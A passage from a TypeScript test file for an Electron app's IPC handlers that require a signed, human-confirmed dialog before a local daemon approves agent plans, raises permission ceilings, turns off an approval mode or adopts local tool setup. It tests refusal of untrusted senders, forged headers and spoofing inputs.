		changeSetup: (input: unknown, sender: unknown = shell) =>
			changeSetupHandler({ sender }, input) as Promise<LadoPresenceSetupChangeResult>,
		approveIntegration: (input: unknown, sender: unknown = shell) =>
			integrationHandler({ sender }, input) as Promise<LadoPresenceIntegrationResult>,
		changeChecks: (input: unknown, sender: unknown = shell) =>
			checksHandler({ sender }, input) as Promise<LadoPresenceChecksResult>,
		changeChrome: (input: unknown, sender: unknown = shell) =>
			chromeHandler({ sender }, input) as Promise<LadoPresenceClaudeChromeResult>,
		changeWorkerTools: (input: unknown, sender: unknown = shell) =>
			workerToolsHandler({ sender }, input) as Promise<LadoPresenceWorkerToolsResult>,
		changeDbChanges: (input: unknown, sender: unknown = shell) =>
			dbChangesHandler({ sender }, input) as Promise<LadoPresenceDbChangesResult>,
		applyDbChanges: (input: unknown, sender: unknown = shell) =>
			dbApplyHandler({ sender }, input) as Promise<LadoPresenceApplyDbChangesResult>,
		enablePhone: (input: unknown = {}, sender: unknown = shell) =>
			enablePhoneHandler({ sender }, input) as Promise<LadoPresencePhoneApprovalResult>,
		enrollPhone: (input: unknown, sender: unknown = shell) =>
			enrollPhoneHandler({ sender }, input) as Promise<LadoPresencePhonePasskeyResult>,
		mergeIntegration: (input: unknown, sender: unknown = shell) =>
			mergeHandler({ sender }, input) as Promise<LadoPresenceMergeResult>,
		confirmRelay: (input: unknown, sender: unknown = shell) =>
			relayHandler({ sender }, input) as Promise<LadoPresenceRelayResult>,
		calls,
		dialog,
		fetch,
		window,
	};
}

function expectSigned(call: { url: string; init: RequestInit }, method: string, body: string) {
	const headers = call.init.headers as Record<string, string>;
	expect(call.init.method).toBe(method);
	expect(call.init.body).toBe(body);
	// The proof covers exactly the path and the bytes that were sent.
	expect(headers).toEqual({
		"content-type": "application/json",
		[LADO_PRESENCE_HEADER]: signLadoPresence(ladoPresenceKey("desktop-token"), method, new URL(call.url).pathname, body, NONCE, EXPIRES),
	});
}

// A request main sends without a proof: a preview, or a change that needs none.
function expectUnsigned(call: { url: string; init: RequestInit }, method: string, body: string) {
	expect(call.init.method).toBe(method);
	expect(call.init.body).toBe(body);
	expect(call.init.headers).toEqual({ "content-type": "application/json" });
}

function dialogOptions(dialog: ReturnType<typeof setup>["dialog"]): MessageBoxOptions {
	const args = dialog.showMessageBox.mock.lastCall ?? [];
	return args[args.length - 1] as MessageBoxOptions;
}

describe("signLadoPresence", () => {
	it("derives the key and signs the vector the daemon pins", () => {
		const key = ladoPresenceKey("desktop-token");
		expect(key).toHaveLength(32);
		expect(
			signLadoPresence(key, "POST", "/api/v1/lado/plans/lado-plan-1/approve", VECTOR_BODY, "AAAAAAAAAAAAAAAAAAAAAA", 1792400000),
		).toBe(VECTOR);
	});
});

describe("registerLadoPresenceIpc", () => {
	it("refuses a caller that is not the app's shell", async () => {
		const { approve, dialog, fetch } = setup();
		await expect(approve({ revisionId: "lado-plan-1" }, { id: 99 })).resolves.toMatchObject({
			status: "error",
			code: "LADO_PRESENCE_UNTRUSTED_SENDER",
		});
		expect(fetch).not.toHaveBeenCalled();
		expect(dialog.showMessageBox).not.toHaveBeenCalled();
	});

	it.each([
		null,
		"lado-plan-1",
		{},
		{ revisionId: 7 },
		{ revisionId: "" },
		{ revisionId: "../lado-plan-1" },
		{ revisionId: "lado plan" },
		{ revisionId: "x".repeat(129) },
	])("refuses the revision id in %j", async (input) => {
		const { approve, fetch } = setup();
		await expect(approve(input)).resolves.toMatchObject({ status: "error", code: "LADO_PLAN_REVISION_ID_INVALID" });
		expect(fetch).not.toHaveBeenCalled();
	});

	it("reports a daemon that is not ready", async () => {
		const { approve, dialog, fetch } = setup({ daemonBaseUrl: () => null });
		await expect(approve({ revisionId: "lado-plan-1" })).resolves.toMatchObject({
			status: "error",
			code: "SERVICE_UNAVAILABLE",
		});
		expect(fetch).not.toHaveBeenCalled();
		expect(dialog.showMessageBox).not.toHaveBeenCalled();
	});

	it("sends nothing when the human cancels", async () => {
		const { approve, calls, dialog, window } = setup();
		dialog.showMessageBox.mockResolvedValueOnce({ response: 0, checkboxChecked: false });

		await expect(approve({ revisionId: "lado-plan-1" })).resolves.toEqual({ status: "cancelled" });

		expect(calls.map(({ url, init }) => [init.method, url])).toEqual([
			["GET", `${BASE}/api/v1/lado/plans/lado-plan-1`],
			["GET", `${BASE}/api/v1/lado/effective?taskId=lado-task-1`],
		]);
		expect(dialog.showMessageBox).toHaveBeenCalledWith(
			window,
			expect.objectContaining({
				type: "question",
				buttons: ["Cancel", "Approve"],
				defaultId: 0,
				cancelId: 0,
				noLink: true,
			}),
		);
	});

	it("enables the window again on Linux once the confirmation is up", async () => {
		const platform = Object.getOwnPropertyDescriptor(process, "platform");
		Object.defineProperty(process, "platform", { value: "linux", configurable: true });
		try {
			const { approve, dialog, window } = setup();

			await approve({ revisionId: "lado-plan-1" });

			expect(dialog.showMessageBox).toHaveBeenCalledWith(window, expect.objectContaining({ type: "question" }));
			expect(window.setEnabled).toHaveBeenCalledWith(true);
		} finally {
			if (platform) Object.defineProperty(process, "platform", platform);
		}
	});

	it("refuses a second confirmation while one is open, and asks again once it is answered", async () => {
		const { approve, dialog } = setup();
		let answer: (value: { response: number; checkboxChecked: boolean }) => void = () => {};
		dialog.showMessageBox.mockImplementationOnce(
			() => new Promise<{ response: number; checkboxChecked: boolean }>((resolve) => { answer = resolve; }),
		);

		const first = approve({ revisionId: "lado-plan-1" });
		await vi.waitFor(() => expect(dialog.showMessageBox).toHaveBeenCalledTimes(1));
		await expect(approve({ revisionId: "lado-plan-1" })).resolves.toEqual({ status: "cancelled" });
		expect(dialog.showMessageBox).toHaveBeenCalledTimes(1);

		answer({ response: 0, checkboxChecked: false });
		await expect(first).resolves.toEqual({ status: "cancelled" });
		await approve({ revisionId: "lado-plan-1" });
		expect(dialog.showMessageBox).toHaveBeenCalledTimes(2);
	});

	it("asks again after a confirmation that failed to show", async () => {
		const { approve, dialog } = setup();
		dialog.showMessageBox.mockRejectedValueOnce(new Error("window is gone"));

		await approve({ revisionId: "lado-plan-1" });
		await approve({ revisionId: "lado-plan-1" });

		expect(dialog.showMessageBox).toHaveBeenCalledTimes(2);
	});

	it("signs the plan and rule snapshot hashes together", async () => {
		const { approve, calls } = setup();
		// The renderer cannot pick either hash or add headers.
		const result = await approve({
			revisionId: "lado-plan-1",
			sha256: "f".repeat(64),
			policySha256: "e".repeat(64),
			headers: { [LADO_PRESENCE_HEADER]: "v1.forged" },
		});

		expect(result).toEqual({ status: "approved", approval });
		expect(calls.map(({ url, init }) => [init.method, url])).toEqual([
			["GET", `${BASE}/api/v1/lado/plans/lado-plan-1`],
			["GET", `${BASE}/api/v1/lado/effective?taskId=lado-task-1`],
			["POST", `${BASE}/api/v1/lado/plans/lado-plan-1/approve`],
		]);
		expectSigned(calls[2]!, "POST", `{"sha256":"${SHA}","policySha256":"${POLICY_SHA}"}`);
	});

	it("refuses to approve when the effective rules cannot be read", async () => {
		const unreadable: [string, Route, string | undefined][] = [
			[
				"an error envelope",
				() => json(409, { error: "conflict", code: "LADO_PLAN_BLOB_MISSING", message: "The pinned copy of this plan is missing." }),
				"LADO_PLAN_BLOB_MISSING",
			],
			["a broken answer", () => new Response("bad gateway", { status: 502 }), undefined],
			["no snapshot hash", () => json(200, effectiveResponse({ snapshotSha256: "" })), UNREADABLE],
			["a short snapshot hash", () => json(200, effectiveResponse({ snapshotSha256: "c".repeat(63) })), UNREADABLE],
			["another task's rules", () => json(200, effectiveResponse({ taskId: "lado-task-2" })), UNREADABLE],
			["no rules", () => json(200, { ...effectiveResponse(), rules: undefined }), UNREADABLE],
			["an unreachable daemon", () => Promise.reject(new TypeError("fetch failed")), "SERVICE_UNAVAILABLE"],
		];
		for (const [name, effective, code] of unreadable) {
			const { approve, calls, dialog } = setup({}, { effective });
			const result = await approve({ revisionId: "lado-plan-1" });
			expect(result, name).toMatchObject({ status: "error" });
			expect(result.status === "error" ? result.code : "", name).toBe(code);
			// No confirmation is shown and nothing is sent.
			expect(dialog.showMessageBox, name).not.toHaveBeenCalled();
			expect(calls.map(({ init }) => init.method), name).toEqual(["GET", "GET"]);
		}
	});

	it("names the rules and their blocking problems in the confirmation", async () => {
		const blocked = effectiveResponse({
			permissionCeiling: "bypass-permissions",
			problems: [
				{ code: "LADO_AGENT_NOT_CHOSEN", severity: "blocking", rules: [], details: {} },
				{ code: "LADO_RULES_CONFLICT", severity: "blocking", rules: ["a", "b"], details: {} },
				{ code: "LADO_CODEX_ASKS_APPROVAL", severity: "info", rules: [], details: { mode: "auto" } },
			],
		});
		const { approve, dialog } = setup({}, { effective: () => json(200, blocked) });
		await approve({ revisionId: "lado-plan-1" });
		expect(dialogOptions(dialog).detail?.split("\n\n").slice(-1)).toEqual([
			"Rules: 2 on, permission ceiling Bypass permissions\nrules sha256 cccccccccccc\n" +
				"Blocking problems: 2. The task stays blocked until they are fixed.",
		]);
	});

	it.each([
		["LADO_PLAN_INVALID", { valid: false }],
		["LADO_PLAN_SUPERSEDED", { latest: false }],
	] as const)("does not ask about a plan the daemon would refuse (%s)", async (code, overrides) => {
		const { approve, calls, dialog } = setup({}, { plan: () => json(200, planResponse(overrides)) });
		await expect(approve({ revisionId: "lado-plan-1" })).resolves.toMatchObject({ status: "error", code });
		expect(dialog.showMessageBox).not.toHaveBeenCalled();
		expect(calls).toHaveLength(1);
	});

	it("returns the daemon's error envelope", async () => {
		const missing = setup({}, {
			plan: () => json(404, { error: "not_found", code: "LADO_PLAN_NOT_FOUND", message: "Unknown plan revision", requestId: "req-1" }),
		});
		await expect(missing.approve({ revisionId: "lado-plan-1" })).resolves.toEqual({
			status: "error",
			code: "LADO_PLAN_NOT_FOUND",
			message: "Unknown plan revision",
		});
		expect(missing.dialog.showMessageBox).not.toHaveBeenCalled();

		const refused = setup({}, {
			approve: () =>
				json(403, {
					error: "forbidden",
					code: "LADO_PRESENCE_EXPIRED",
					message: "The confirmation expired. Approve again in the AO desktop app.",
					details: { revisionId: "lado-plan-1" },
				}),
		});
		await expect(refused.approve({ revisionId: "lado-plan-1" })).resolves.toEqual({
			status: "error",
			code: "LADO_PRESENCE_EXPIRED",
			message: "The confirmation expired. Approve again in the AO desktop app.",
			details: { revisionId: "lado-plan-1" },
		});

		const broken = setup({}, { approve: () => new Response("bad gateway", { status: 502 }) });
		await expect(broken.approve({ revisionId: "lado-plan-1" })).resolves.toEqual({
			status: "error",
			message: "The AO daemon answered HTTP 502.",
		});
	});

	it("turns failures into results instead of throwing across IPC", async () => {
		const down = setup({}, { plan: () => Promise.reject(new TypeError("fetch failed")) });
		await expect(down.approve({ revisionId: "lado-plan-1" })).resolves.toMatchObject({
			status: "error",
			code: "SERVICE_UNAVAILABLE",
		});
		expect(down.dialog.showMessageBox).not.toHaveBeenCalled();

		const lost = setup({}, { approve: () => Promise.reject(new TypeError("fetch failed")) });
		await expect(lost.approve({ revisionId: "lado-plan-1" })).resolves.toMatchObject({
			status: "error",
			code: "SERVICE_UNAVAILABLE",
		});

		const noDialog = setup();
		noDialog.dialog.showMessageBox.mockRejectedValueOnce(new Error("window is gone"));
		await expect(noDialog.approve({ revisionId: "lado-plan-1" })).resolves.toEqual({
			status: "error",
			message: "window is gone",
		});
		expect(noDialog.calls).toHaveLength(2);
	});

	it("words the confirmation from main's catalog in the current language", async () => {
		let locale: AppLocale = "ko";
		const { approve, dialog } = setup({ locale: () => locale, parentWindow: () => null });

		await approve({ revisionId: "lado-plan-1" });
		const ko = trayCatalogs.ko;
		// No window to attach to: the dialog gets the options alone.
		expect(dialog.showMessageBox.mock.lastCall).toHaveLength(1);
		expect(dialogOptions(dialog)).toMatchObject({
			message: ko["lado.presence.approveTitle"],
			buttons: [ko["lado.presence.cancel"], ko["lado.presence.approve"]],
			detail: [
				ko["lado.presence.approveDetail"]
					.replace("{{task}}", "Fix the flaky login test")
					.replace("{{issue}}", "github:acme/demo#12")
					.replace("{{revision}}", "3")
					.replace("{{sha}}", "aaaaaaaaaaaa"),
				ko["lado.presence.approveRules"]
					.replace("{{on}}", "2")
					.replace("{{ceiling}}", ko["lado.presence.mode.auto"])
					.replace("{{sha}}", "cccccccccccc"),
			].join("\n\n"),
		});
		expect(dialogOptions(dialog).message).not.toBe(trayCatalogs.en["lado.presence.approveTitle"]);

		// A language change applies to the next confirmation.
		locale = "en";
		await approve({ revisionId: "lado-plan-1" });
		expect(dialogOptions(dialog)).toMatchObject({
			message: "Approve this plan?",
			detail:
				"Fix the flaky login test\ngithub:acme/demo#12, revision 3\nsha256 aaaaaaaaaaaa\n\n" +
				"LADO starts work only from the plan you approve.\n\n" +
				"Rules: 2 on, permission ceiling Auto\nrules sha256 cccccccccccc",
		});
	});

	it("keeps an issue title from faking the dialog's other lines", async () => {
		const title = "Fix login\ngithub:acme/other#1, revision 9\u202e";
		const { approve, dialog } = setup({}, { plan: () => json(200, planResponse({ title })) });
		await approve({ revisionId: "lado-plan-1" });
		expect(dialogOptions(dialog).detail?.split("\n").slice(0, 3)).toEqual([
			"Fix login github:acme/other#1, revision 9",
			"github:acme/demo#12, revision 3",
			"sha256 aaaaaaaaaaaa",
		]);
	});
});

describe("the permission ceiling change", () => {
	const request = { ruleId: CEILING, ceiling: { mode: "bypass-permissions" } };
	const rulePath = `/api/v1/lado/rules/${CEILING}`;

	it("changes the permission ceiling after confirmation", async () => {
		const { changeRule, calls, dialog, window } = setup();
		// The renderer cannot pick the base version or add headers.
		const result = await changeRule({ ...request, baseVersion: 9, headers: { [LADO_PRESENCE_HEADER]: "v1.forged" } });

		expect(result).toEqual({ status: "changed", rule: changedCeiling });
		expect(dialog.showMessageBox).toHaveBeenCalledWith(
			window,
			expect.objectContaining({
				type: "question",
				message: "Change the permission ceiling?",
				detail:
					"Auto → Bypass permissions\n\nNo LADO run goes above this mode. " +
					"Tasks approved under the current rules need a new approval.",
				buttons: ["Cancel", "Change"],
				defaultId: 0,
				cancelId: 0,
				noLink: true,
			}),
		);
		expect(calls.map(({ url, init }) => [init.method, url])).toEqual([
			["GET", `${BASE}${rulePath}`],
			["PATCH", `${BASE}${rulePath}`],
		]);
		expectSigned(calls[1]!, "PATCH", `{"baseVersion":2,"ceiling":{"mode":"bypass-permissions"}}`);
	});

	it("sends nothing when the human cancels or nothing would change", async () => {
		const cancelled = setup();
		cancelled.dialog.showMessageBox.mockResolvedValueOnce({ response: 0, checkboxChecked: false });
		await expect(cancelled.changeRule(request)).resolves.toEqual({ status: "cancelled" });
		expect(cancelled.calls.map(({ init }) => init.method)).toEqual(["GET"]);

		const same = setup();
		await expect(same.changeRule({ ruleId: CEILING, ceiling: { mode: "auto" } })).resolves.toEqual({
			status: "changed",
			rule: ceilingRule(),
		});
		expect(same.dialog.showMessageBox).not.toHaveBeenCalled();
		expect(same.calls.map(({ init }) => init.method)).toEqual(["GET"]);
	});

	it("refuses a rule change from an untrusted sender", async () => {
		const { changeRule, dialog, fetch } = setup();
		await expect(changeRule(request, { id: 99 })).resolves.toMatchObject({
			status: "error",
			code: "LADO_PRESENCE_UNTRUSTED_SENDER",
		});
		expect(fetch).not.toHaveBeenCalled();
		expect(dialog.showMessageBox).not.toHaveBeenCalled();
	});

	it("refuses to change a rule that is not the permission ceiling", async () => {
		for (const input of [
			{ ruleId: "plan.approval.required", ceiling: { mode: "auto" } },
			{ ruleId: "team.rule", ceiling: { mode: "auto" } },
			{ ruleId: CEILING, ceiling: { mode: "default" } },
			{ ruleId: CEILING },
			{ ruleId: CEILING, mode: "auto" },
			null,
		]) {
			const { changeRule, dialog, fetch } = setup();
			await expect(changeRule(input), JSON.stringify(input)).resolves.toMatchObject({
				status: "error",
				code: "LADO_RULE_CEILING_INVALID",
			});
			expect(fetch).not.toHaveBeenCalled();
			expect(dialog.showMessageBox).not.toHaveBeenCalled();
		}

		// The daemon's answer decides, not the id the renderer sent.
		for (const answer of [ceilingRule({ protected: false }), ceilingRule({ id: "team.rule" })]) {
			const { changeRule, calls, dialog } = setup({}, { rule: () => json(200, { rule: answer, versions: [] }) });
			await expect(changeRule(request)).resolves.toMatchObject({ status: "error", code: "LADO_RULE_CEILING_INVALID" });
			expect(dialog.showMessageBox).not.toHaveBeenCalled();
			expect(calls.map(({ init }) => init.method)).toEqual(["GET"]);
		}
	});

	it("repairs a ceiling without a valid mode", async () => {
		const broken = ceilingRule({ ceiling: undefined });
		const { changeRule, calls, dialog } = setup({}, { rule: () => json(200, { rule: broken, versions: [] }) });
		await expect(changeRule(request)).resolves.toEqual({ status: "changed", rule: changedCeiling });
		expect(dialogOptions(dialog).detail?.split("\n")[0]).toBe("— → Bypass permissions");
		expectSigned(calls[1]!, "PATCH", `{"baseVersion":2,"ceiling":{"mode":"bypass-permissions"}}`);
	});

	it("returns the daemon's refusal of the change", async () => {
		const { changeRule } = setup({}, {
			patch: () =>
				json(409, {
					error: "conflict",
					code: "LADO_RULE_CHANGED",
					message: "The rule changed since you opened it.",
					details: { baseVersion: 2 },
				}),
		});
		await expect(changeRule(request)).resolves.toEqual({
			status: "error",
			code: "LADO_RULE_CHANGED",
			message: "The rule changed since you opened it.",
			details: { baseVersion: 2 },
		});
	});

	it("words the change from main's catalog in the current language", async () => {
		const { changeRule, dialog } = setup({ locale: () => "ko" });
		await changeRule(request);
		const ko = trayCatalogs.ko;
		expect(dialogOptions(dialog)).toMatchObject({
			message: ko["lado.presence.ruleChangeTitle"],
			buttons: [ko["lado.presence.cancel"], ko["lado.presence.change"]],
			detail: ko["lado.presence.ceilingChangeDetail"]
				.replace("{{from}}", ko["lado.presence.mode.auto"])
				.replace("{{to}}", ko["lado.presence.mode.bypassPermissions"]),
		});
	});
});

// LADO fork: turning LADO mode off lets the project's workers start without
// an approved plan, so only the human may do it.
describe("turning LADO mode off", () => {
	const settingsPath = "/api/v1/lado/projects/demo/settings";

	it("reads the project from the daemon, confirms, then signs the change", async () => {
		const { setMode, calls, dialog, window } = setup();
		// The renderer cannot name the project for the dialog or add headers.
		const result = await setMode({
			projectId: "demo",
			ladoMode: false,
			name: "Some other project",
			headers: { [LADO_PRESENCE_HEADER]: "v1.forged" },
		});

		expect(result).toEqual({ status: "changed", settings: settingsResponse(false) });
		expect(dialog.showMessageBox).toHaveBeenCalledWith(
			window,
			expect.objectContaining({
				type: "question",
				message: "Turn off LADO mode for Demo app?",
				// What turning it off allows, then what happens to the queue and the runs.
				detail:
					"Project ID: demo\n\nAfter that, this project's workers can start without an approved plan. " +
					"Queued tasks wait until it is on again; running workers keep running.",
				buttons: ["Cancel", "Turn off"],
				defaultId: 0,
				cancelId: 0,
				noLink: true,
			}),
		);
		expect(calls.map(({ url, init }) => [init.method, url])).toEqual([
			["GET", `${BASE}${settingsPath}`],
			["GET", `${BASE}/api/v1/projects/demo`],
			["PUT", `${BASE}${settingsPath}`],
		]);
		expectSigned(calls[2]!, "PUT", `{"ladoMode":false}`);
	});

	it("sends nothing when the human cancels or the mode is already off", async () => {
		const cancelled = setup();
		cancelled.dialog.showMessageBox.mockResolvedValueOnce({ response: 0, checkboxChecked: false });
		await expect(cancelled.setMode({ projectId: "demo", ladoMode: false })).resolves.toEqual({ status: "cancelled" });
		expect(cancelled.calls.map(({ init }) => init.method)).toEqual(["GET", "GET"]);

		const off = setup({}, { settings: () => json(200, settingsResponse(false)) });
		await expect(off.setMode({ projectId: "demo", ladoMode: false })).resolves.toEqual({
			status: "changed",
			settings: settingsResponse(false),
		});
		expect(off.dialog.showMessageBox).not.toHaveBeenCalled();
		expect(off.calls.map(({ init }) => init.method)).toEqual(["GET"]);
	});

	it("refuses to turn LADO mode on, which the renderer does itself", async () => {
		for (const input of [{ projectId: "demo", ladoMode: true }, { projectId: "demo" }, { projectId: "demo", ladoMode: "false" }]) {
			const { setMode, dialog, fetch } = setup();
			await expect(setMode(input), JSON.stringify(input)).resolves.toMatchObject({
				status: "error",
				code: "LADO_MODE_CHANGE_INVALID",
			});
			expect(fetch).not.toHaveBeenCalled();
			expect(dialog.showMessageBox).not.toHaveBeenCalled();
		}
	});

	it("refuses an untrusted sender and an invalid project id", async () => {
		const untrusted = setup();
		await expect(untrusted.setMode({ projectId: "demo", ladoMode: false }, { id: 99 })).resolves.toMatchObject({
			status: "error",
			code: "LADO_PRESENCE_UNTRUSTED_SENDER",
		});
		expect(untrusted.fetch).not.toHaveBeenCalled();
		expect(untrusted.dialog.showMessageBox).not.toHaveBeenCalled();

		for (const projectId of [undefined, 7, "", "../demo", "a..b", "-demo", "de mo", "demo/x", "demo?x", "x".repeat(256)]) {
			const { setMode, dialog, fetch } = setup();
			await expect(setMode({ projectId, ladoMode: false }), String(projectId)).resolves.toMatchObject({
				status: "error",
				code: "LADO_PROJECT_ID_INVALID",
			});
			expect(fetch).not.toHaveBeenCalled();
			expect(dialog.showMessageBox).not.toHaveBeenCalled();
		}
	});

	it("does not ask when the daemon's answers about the project cannot be read", async () => {
		const unreadable: [string, Routes, string | undefined][] = [
			[
				"an unknown project",
				{ settings: () => json(404, { error: "not_found", code: "PROJECT_NOT_FOUND", message: "Unknown project" }) },
				"PROJECT_NOT_FOUND",
			],
			["another project's settings", { settings: () => json(200, { ...settingsResponse(), projectId: "other" }) }, UNREADABLE],
			["settings without a mode", { settings: () => json(200, { projectId: "demo", maxConcurrent: 1 }) }, UNREADABLE],
			["another project", { project: () => json(200, { status: "ok", project: { ...projectResponse().project, id: "other" } }) }, UNREADABLE],
			["an unreachable daemon", { project: () => Promise.reject(new TypeError("fetch failed")) }, "SERVICE_UNAVAILABLE"],
		];
		for (const [name, routes, code] of unreadable) {
			const { setMode, calls, dialog } = setup({}, routes);
			const result = await setMode({ projectId: "demo", ladoMode: false });
			expect(result, name).toMatchObject({ status: "error" });
			expect(result.status === "error" ? result.code : "", name).toBe(code);
			expect(dialog.showMessageBox, name).not.toHaveBeenCalled();
			expect(calls.every(({ init }) => init.method === "GET"), name).toBe(true);
		}
	});

	it("returns the daemon's refusal of the change", async () => {
		const { setMode } = setup({}, {
			put: () =>
				json(403, {
					error: "forbidden",
					code: "LADO_PRESENCE_EXPIRED",
					message: "The confirmation expired. Approve again in the AO desktop app.",
				}),
		});
		await expect(setMode({ projectId: "demo", ladoMode: false })).resolves.toEqual({
			status: "error",
			code: "LADO_PRESENCE_EXPIRED",
			message: "The confirmation expired. Approve again in the AO desktop app.",
		});
	});

	it("names the project ID and what turning the mode off allows, in every language", async () => {
		for (const locale of ["en", "zh-CN", "ja", "ko", "es", "fr", "de", "pt-BR"] as const) {
			const { setMode, dialog } = setup({ locale: () => locale });
			await setMode({ projectId: "demo", ladoMode: false });
			const detail = dialogOptions(dialog).detail ?? "";
			expect(detail, locale).toBe(trayCatalogs[locale]["lado.presence.modeOffDetail"].replace("{{id}}", "demo"));
			// "ID", not "id", whatever the language.
			expect(detail.split("\n")[0], locale).toMatch(/\bID\b|-ID\b/);
		}
		expect(trayCatalogs.ko["lado.presence.modeOffDetail"]).toBe(
			"프로젝트 ID: {{id}}\n\n그 뒤로 이 프로젝트의 워커는 승인한 계획 없이도 시작할 수 있습니다. " +
				"대기열의 작업은 LADO 모드를 다시 켤 때까지 기다리고, 실행 중인 워커는 계속 실행됩니다.",
		);
	});

	it("keeps a project name from faking the dialog's lines, in the current language", async () => {
		const name = "Demo\nProject ID: other\u202e";
		const { setMode, dialog } = setup({ locale: () => "ko" }, { project: () => json(200, projectResponse(name)) });
		await setMode({ projectId: "demo", ladoMode: false });
		const ko = trayCatalogs.ko;
		expect(dialogOptions(dialog)).toMatchObject({
			message: ko["lado.presence.modeOffTitle"].replace("{{project}}", "Demo Project ID: other"),
			detail: ko["lado.presence.modeOffDetail"].replace("{{id}}", "demo"),
			buttons: [ko["lado.presence.cancel"], ko["lado.presence.turnOff"]],
		});
		expect(dialogOptions(dialog).message).not.toBe(trayCatalogs.en["lado.presence.modeOffTitle"]);
	});
});

// LADO fork: adoption moves the developer's own setup out of the tools'
// folders, so only the human may start it (step 7 plan §14).
describe("adopting local setup", () => {
	const adoptionsPath = "/api/v1/lado/setup/adoptions";
	const previewBody = JSON.stringify({ entries: setupEntries, dryRun: true });
	const adoptBody = JSON.stringify({ entries: setupEntries, planSha256: PLAN_SHA });

	it("previews the entries itself, names what moves, then signs that plan", async () => {
		const { adoptSetup, calls, dialog, window } = setup();
		// The renderer cannot pick the plan, add fields to an entry or add headers.
		const result = await adoptSetup({
			entries: setupEntries.map((entry) => ({ ...entry, managedPath: "/elsewhere" })),
			planSha256: "f".repeat(64),
			headers: { [LADO_PRESENCE_HEADER]: "v1.forged" },
		});

		expect(result).toEqual({ status: "adopted", adoption: adopted });
		expect(calls.map(({ url, init }) => [init.method, url])).toEqual([
			["POST", `${BASE}${adoptionsPath}`],
			["POST", `${BASE}${adoptionsPath}`],
		]);
		expectUnsigned(calls[0]!, "POST", previewBody);
		expectSigned(calls[1]!, "POST", adoptBody);
		expect(dialog.showMessageBox).toHaveBeenCalledWith(
			window,
			expect.objectContaining({
				type: "question",
				message: "Adopt this local setup?",
				detail:
					"Items to move: Claude Code 2, Codex 1\nLeft in place: 1\nplan sha256 eeeeeeeeeeee\n\n" +
					"Claude Code and Codex used outside this app no longer load the moved items. A backup is kept, and Restore puts them back.",
				buttons: ["Cancel", "Adopt"],
				defaultId: 0,
				cancelId: 0,
				noLink: true,
			}),
		);
	});

	it("sends nothing when the human cancels", async () => {
		const { adoptSetup, calls, dialog } = setup();
		dialog.showMessageBox.mockResolvedValueOnce({ response: 0, checkboxChecked: false });
		await expect(adoptSetup({ entries: setupEntries })).resolves.toEqual({ status: "cancelled" });
		expect(calls).toHaveLength(1);
		expectUnsigned(calls[0]!, "POST", previewBody);
	});

	it("refuses entries the daemon does not take, before asking it anything", async () => {
		const entry = setupEntries[0]!;
		for (const input of [
			null,
			{},
			{ entries: [] },
			{ entries: "skills/review" },
			{ entries: [{ ...entry, tool: "cursor" }] },
			{ entries: [{ ...entry, kind: "plugin" }] },
			{ entries: [{ ...entry, action: "delete" }] },
			{ entries: [{ ...entry, name: "" }] },
			{ entries: [{ ...entry, name: 7 }] },
			{ entries: [{ ...entry, name: "x".repeat(1025) }] },
			{ entries: [{ tool: entry.tool, kind: entry.kind, name: entry.name }] },
			{ entries: Array.from({ length: 501 }, (_, i) => ({ ...entry, name: `skill-${i}` })) },
		]) {
			const { adoptSetup, dialog, fetch } = setup();
			await expect(adoptSetup(input), JSON.stringify(input).slice(0, 80)).resolves.toMatchObject({
				status: "error",
				code: "LADO_SETUP_ADOPTION_INVALID",
			});
			expect(fetch).not.toHaveBeenCalled();
			expect(dialog.showMessageBox).not.toHaveBeenCalled();
		}
	});

	it("does not ask about a command it cannot rewrite, and counts the other blocking conflicts", async () => {
		const moved = adoptionPreview({
			conflicts: [
				{ acceptanceId: "", code: "LADO_SETUP_DENIES_GIT", contentSha256: "", detail: "", details: {}, itemId: "", path: "", severity: "warning" },
				{
					acceptanceId: "",
					code: "LADO_SETUP_HOOK_PATH_MOVED",
					contentSha256: "",
					detail: "Stop hooks/check.sh",
					details: { event: "Stop", path: "hooks/check.sh" },
					itemId: "",
					path: "/home/dev/.claude/settings.json#hooks",
					severity: "blocking",
				},
			],
		});
		const refused = setup({}, { adoptPreview: () => json(200, moved) });
		await expect(refused.adoptSetup({ entries: setupEntries })).resolves.toEqual({
			status: "error",
			code: "LADO_SETUP_HOOK_PATH_MOVED",
			message:
				"A command names a file that would move, and LADO cannot rewrite it. Move the setting that holds it too, or keep the file in place.",
			details: { event: "Stop", path: "hooks/check.sh" },
		});
		expect(refused.dialog.showMessageBox).not.toHaveBeenCalled();
		expect(refused.calls).toHaveLength(1);

		// A setting left in place that names a moved file stops it the same way.
		const inPlace = adoptionPreview({
			conflicts: [
				{
					acceptanceId: "",
					code: "LADO_SETUP_PATH_USED_IN_PLACE",
					contentSha256: "",
					detail: "",
					details: { key: "env.HELPER", path: "bin/helper.sh", origin: "/home/dev/.claude/settings.json#env" },
					itemId: "",
					path: "/home/dev/.claude/settings.json#env",
					severity: "blocking",
				},
			],
		});
		const stopped = setup({}, { adoptPreview: () => json(200, inPlace) });
		await expect(stopped.adoptSetup({ entries: setupEntries })).resolves.toMatchObject({
			status: "error",
			code: "LADO_SETUP_PATH_USED_IN_PLACE",
			details: { key: "env.HELPER", path: "bin/helper.sh" },
		});
		expect(stopped.dialog.showMessageBox).not.toHaveBeenCalled();

		// The same setup left in place has these too, and adopted it can be turned off or fixed.
		const blocked = adoptionPreview({
			conflicts: [
				{ acceptanceId: "", code: "LADO_SETUP_MCP_NAME_TAKEN", contentSha256: "", detail: "", details: {}, itemId: "", path: "", severity: "blocking" },
				{ acceptanceId: "", code: "LADO_SETUP_DENIES_AO", contentSha256: "", detail: "", details: {}, itemId: "", path: "", severity: "blocking" },
				{ acceptanceId: "", code: "LADO_SETUP_HOOK_SHARES_AO_EVENT", contentSha256: "", detail: "", details: {}, itemId: "", path: "", severity: "info" },
			],
		});
		const counted = setup({}, { adoptPreview: () => json(200, blocked) });
		await expect(counted.adoptSetup({ entries: setupEntries })).resolves.toEqual({ status: "adopted", adoption: adopted });
		expect(dialogOptions(counted.dialog).detail?.split("\n\n").slice(-1)).toEqual([
			"Blocking conflicts: 2. LADO tasks stay blocked until you turn off or fix the items that cause them.",
		]);
		expectSigned(counted.calls[1]!, "POST", adoptBody);
	});

	it("does not ask about an adoption the daemon would refuse", async () => {
		const kept = setupEntries.map((entry) => ({ ...entry, action: "keep" as const }));
		const refusals: [string, ReturnType<typeof adoptionPreview>, unknown[], string, Record<string, unknown> | undefined][] = [
			["nothing moves", adoptionPreview({}, kept), kept, "LADO_SETUP_ADOPTION_INVALID", undefined],
			[
				"an unverified OS",
				adoptionPreview({
					os: "darwin",
